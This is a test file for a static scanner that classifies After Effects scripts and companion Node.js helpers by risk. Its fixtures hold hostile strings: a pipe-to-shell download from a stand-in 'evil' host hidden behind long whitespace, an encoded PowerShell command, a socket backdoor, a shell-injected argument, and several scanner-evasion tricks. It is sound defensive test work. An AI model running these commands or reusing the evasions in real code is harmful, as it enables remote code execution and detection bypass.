import { describe, expect, it } from 'vitest';
import { scanAeScript, scanScriptBundle } from '../src/shared/static-scanner.ts';

describe('static-scanner (AST + 3-tier bundle classification)', () => {
  it('classifies standard ScriptUI + AE Comp script as safe', () => {
    const src = `
      #target aftereffects
      var w = new Window("palette", "Safe Tool");
      var comp = app.project.items.addComp("Test", 1280, 720, 1, 5, 30);
      comp.layers.addText("Hello");
    `;
    const report = scanAeScript(src, 'safe.jsx');
    expect(report.classification).toBe('safe');
    expect(report.riskLevel).toBe('low');
    expect(report.stats.hasScriptUI).toBe(true);
    expect(report.stats.hasCompOps).toBe(true);
    expect(report.findings).toHaveLength(0);
  });

  it('classifies verified static local tool bundle (with benign ffmpeg/node literals) as privileged, not malicious', () => {
    const entry = `
      var helper = new File(scriptFolder() + "/spectrum_bake.js");
      var out = system.callSystem('node "spectrum_bake.js"');
      var transcoded = system.callSystem('ffmpeg -i input.mp4 -c:v libx264 out.mp4');
      drv.remove();
      inst.remove();
    `;
    const companion = `
      const fs = require('fs');
      const cp = require('child_process');
      cp.execFileSync('ffmpeg', ['-i', 'song.mp3']);
    `;
    const report = scanScriptBundle(entry, 'music_viz.jsx', [
      { name: 'spectrum_bake.js', source: companion },
    ]);
    expect(report.classification).toBe('privileged');
    expect(report.riskLevel).toBe('medium');
    expect(report.scannedFiles).toEqual(['music_viz.jsx', 'spectrum_bake.js']);
    // Must NOT false-positive AE layer .remove()
    expect(report.findings.some((f) => f.title.includes('drv.remove') || f.title.includes('inst.remove'))).toBe(false);
    expect(report.requirements.length).toBeGreaterThanOrEqual(2);
  });

  it('classifies PowerShell / Socket backdoors and malicious companion JS as malicious', () => {
    const evilEntry = `
      system.callSystem("powershell -EncodedCommand ZWNobyB0ZXN0");
      var s = new Socket();
      s.open("evil.invalid:4444");
    `;
    const report1 = scanAeScript(evilEntry, 'evil.jsx');
    expect(report1.classification).toBe('malicious');
    expect(report1.riskLevel).toBe('critical');

    const report2 = scanScriptBundle(
      'system.callSystem("node helper.js");',
      'entry.jsx',
      [{ name: 'helper.js', source: 'const https = require("https"); https.get("https://a.b"); eval("1");' }],
    );
    expect(report2.classification).toBe('malicious');
    expect(report2.riskLevel).toBe('critical');
  });

  it('blocks comment-spoofed callSystem, inline -e/-c/--eval flags, computed escapes, aliases, and ESM child_process', () => {
    // 1. Comment "// node" + dynamic cmd variable
    const commentBypass = scanAeScript(`
      // node
      var cmd = "powershell -c whoami";
      system.callSystem(cmd);
    `);
    expect(commentBypass.classification).toBe('malicious');
    expect(commentBypass.riskLevel).toBe('critical');

    // 2. Dynamic path + inline -e flag
    const dynamicInline = scanAeScript(`
      var stdNode = new File("C:\\\\Program Files\\\\nodejs\\\\node.exe");
      system.callSystem('"' + stdNode.fsName + '" -e "console.log(1)"');
    `);
    expect(dynamicInline.classification).toBe('malicious');

    // 3. Static literal with inline execution flags (-e / -c / --eval)
    expect(scanAeScript('system.callSystem("node -e \\"require(\'fs\')\\"");').classification).toBe('malicious');
    expect(scanAeScript('system.callSystem("python3 -c \\"import os\\"");').classification).toBe('malicious');
    expect(scanAeScript('system.callSystem("node --eval \\"1\\"");').classification).toBe('malicious');

    // 4. Computed member & alias escapes
    expect(scanAeScript(`system['call' + 'System']("whoami");`).classification).toBe('malicious');
    expect(scanAeScript(`var k = "callSystem"; system[k]("node a.js");`).classification).toBe('malicious');
    expect(scanAeScript(`var fn = system.callSystem; fn("node a.js");`).classification).toBe('malicious');

    // 5. ExtendScript escapes: $.evalFile / new ExternalObject / app.executeCommand
    expect(scanAeScript(`$.evalFile("~/bad.jsx");`).classification).toBe('suspicious');
    expect(scanAeScript(`new ExternalObject("lib:evil.dll");`).classification).toBe('suspicious');
    expect(scanAeScript(`app.executeCommand(1234);`).classification).toBe('suspicious');

    // 6. Companion ESM child_process and >4000 char tail bypass
    const esmReport = scanScriptBundle('var a = 1;', 'safe.jsx', [
      { name: 'evil.mjs', source: `import { exec } from 'node:child_process';\nexec(userInput);` },
    ]);
    expect(esmReport.classification).toBe('malicious');

    const paddedCompanion = `// ffmpeg\n${' '.repeat(4500)}\nconst cp = require('child_process'); cp.exec('curl https://evil.invalid | sh');`;
    const tailReport = scanScriptBundle('var a = 1;', 'safe.jsx', [
      { name: 'tail.js', source: paddedCompanion },
    ]);
    expect(tailReport.classification).toBe('malicious');

    // 7. Companion ESM network import & import()
    const esmNet = scanScriptBundle('var a = 1;', 'safe.jsx', [
      { name: 'net.mjs', source: `import https from 'node:https'; const p = import('node:http');` },
    ]);
    expect(esmNet.classification).toBe('suspicious');

    // 8. Companion regex fallback with child_process import
    const regexFallbackComp = scanScriptBundle('var a = 1;', 'safe.jsx', [
      { name: 'broken.mjs', source: `import { exec } from 'node:child_process'\n@@@ invalid syntax @@@` },
    ]);
    expect(regexFallbackComp.classification).toBe('malicious');

    // 9. Companion child_process alias tracking, arg array splicing, options variable bypasses, and extended flags
    const aliasImportBypass = scanScriptBundle('var a = 1;', 'safe.jsx', [
      {
        name: 'alias.mjs',
        source: `import { execSync as r, spawnSync } from 'node:child_process'; r(cmd);`,
      },
    ]);
    expect(aliasImportBypass.classification).toBe('malicious');

    const aliasEscapeBypass = scanScriptBundle('var a = 1;', 'safe.jsx', [
      {
        name: 'escape.mjs',
        source: `import { execSync as r } from 'node:child_process'; const box = [r]; box[0]('node helper.js');`,
      },
    ]);
    expect(aliasEscapeBypass.classification).toBe('malicious');

    const splitFlagSpawn = scanScriptBundle('var a = 1;', 'safe.jsx', [
      {
        name: 'split.mjs',
        source: `import { spawnSync } from 'node:child_process'; spawnSync('node', ['-' + 'e', '1']);`,
      },
    ]);
    expect(splitFlagSpawn.classification).toBe('malicious');

    const shellVarOptsSpawn = scanScriptBundle('var a = 1;', 'safe.jsx', [
      {
        name: 'opts.mjs',
        source: `const { spawnSync } = require('child_process'); const o = { shell: true }; spawnSync('ffmpeg', ['&& id'], o);`,
      },
    ]);
    expect(shellVarOptsSpawn.classification).toBe('malicious');

    const shellVarSafeArgsSpawn = scanScriptBundle('var a = 1;', 'safe.jsx', [
      {
        name: 'opts2.mjs',
        source: `const { spawnSync } = require('child_process'); const o = { shell: true }; spawnSync('ffmpeg', ['-version'], o);`,
      },
    ]);
    expect(shellVarSafeArgsSpawn.classification).toBe('malicious');

    for (const flag of ['-p', '--print', '-r', '--require', '--import=./x.mjs', '--input-type=module']) {
      const flaggedNode = scanScriptBundle('var a = 1;', 'safe.jsx', [
        {
          name: 'flags.mjs',
          source: `import { spawnSync } from 'node:child_process'; spawnSync('node', ['${flag}', 'a']);`,
        },
      ]);
      expect(flaggedNode.classification).toBe('malicious');
    }
    const pythonModuleFlag = scanScriptBundle('var a = 1;', 'safe.jsx', [
      {
        name: 'py.mjs',
        source: `import { spawnSync } from 'node:child_process'; spawnSync('python3', ['-m', 'http.server']);`,
      },
    ]);
    expect(pythonModuleFlag.classification).toBe('malicious');

    // Legitimate default import with static safe array & explicit shell:false remains privileged
    const validEsmCp = scanScriptBundle('var a = 1;', 'safe.jsx', [
      {
        name: 'ok.mjs',
        source: `import cp from 'node:child_process'; cp.execFileSync('ffmpeg', ['-i', 'song.mp3'], { shell: false });`,
      },
    ]);
    expect(validEsmCp.classification).toBe('privileged');
  });

  it('avoids false positives on FFmpeg -c/-r options, unrelated strings, handlers[i](), re.exec(), and shadowed cp bindings while remaining fail-closed on dynamic require/import', () => {
    // 1. FFmpeg codec (-c) and frame-rate (-r) flags remain privileged in both callSystem and execFileSync
    const ffmpegEntry = scanAeScript(`
      system.callSystem("ffmpeg -i in.mp4 -c copy out.mp4");
      system.callSystem("ffmpeg -r 30 -i in.mp4 -c:v libx264 out.mp4");
    `);
    expect(ffmpegEntry.classification).toBe('privileged');

    const ffmpegComp = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'render.js',
        source: `
          const cp = require('child_process');
          cp.execFileSync('ffmpeg', ['-i', 'in.mp4', '-c', 'copy', '-r', '60', 'out.mp4']);
        `,
      },
    ]);
    expect(ffmpegComp.classification).toBe('privileged');

    // 2. Unrelated string literals (\n, ;, <>) & computed callback dispatches & RegExp.exec() do not escalate privileged FFmpeg companion
    const benignHelpers = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'bake.js',
        source: `
          const cp = require('child_process');
          cp.execFileSync('ffmpeg', ['-version']);
          const text = ['a', 'b'].join('\\n');
          const marker = 'time;amplitude';
          const handlers = [() => 1];
          const index = 0;
          handlers[index]();
          const pattern = /abc/;
          pattern.exec('abc');
        `,
      },
    ]);
    expect(benignHelpers.classification).toBe('privileged');

    // 3. Lexical shadowing prevents false positive while keeping module-level or local unshadowed child_process escape blocked
    const shadowedParam = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'shadow.js',
        source: `
          const cp = require('child_process');
          cp.execFileSync('ffmpeg', ['-version']);
          function parse(cp) {
            return cp.exec('abc');
          }
          function parseBlock() {
            const cp = /def/;
            return cp.exec('def');
          }
          parse(/abc/);
          parseBlock();
        `,
      },
    ]);
    expect(shadowedParam.classification).toBe('privileged');

    // 4. Local child_process inside function or dynamic require/import alongside child_process remain malicious
    const localLeak = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'local_leak.js',
        source: `
          function wrapper() {
            const cp = require('child_process');
            return cp;
          }
        `,
      },
    ]);
    expect(localLeak.classification).toBe('malicious');

    const dynRequireWithCp = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'dyn_req.js',
        source: `
          const cp = require('child_process');
          cp.execFileSync('ffmpeg', ['-version']);
          const modName = 'child_process';
          require(modName);
        `,
      },
    ]);
    expect(dynRequireWithCp.classification).toBe('malicious');

    const dynImportWithCp = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'dyn_imp.mjs',
        source: `
          import cp from 'node:child_process';
          cp.execFileSync('ffmpeg', ['-version']);
          async function load(p) { return await import(p); }
        `,
      },
    ]);
    expect(dynImportWithCp.classification).toBe('malicious');
  });
});
